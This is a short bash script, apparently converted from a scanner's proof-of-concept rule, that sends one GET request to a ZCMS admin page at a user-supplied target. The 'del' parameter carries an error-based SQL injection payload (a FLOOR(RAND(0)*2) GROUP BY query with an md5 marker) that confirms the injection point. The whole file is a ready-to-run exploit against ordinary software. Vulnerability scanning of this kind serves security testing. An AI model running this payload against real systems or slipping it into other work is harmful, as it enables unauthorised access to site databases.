#!/bin/bash
# Converted from pocs\zcms-v3-sqli.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/admin/cms_channel.php?del=123456+AND+(SELECT+1+FROM(SELECT+COUNT(*)%2cCONCAT(0x7e%2cmd5(202072102)%2c0x7e%2cFLOOR(RAND(0)*2))x+FROM+INFORMATION_SCHEMA.CHARACTER_SETS+GROUP+BY+x)a)--%2b"
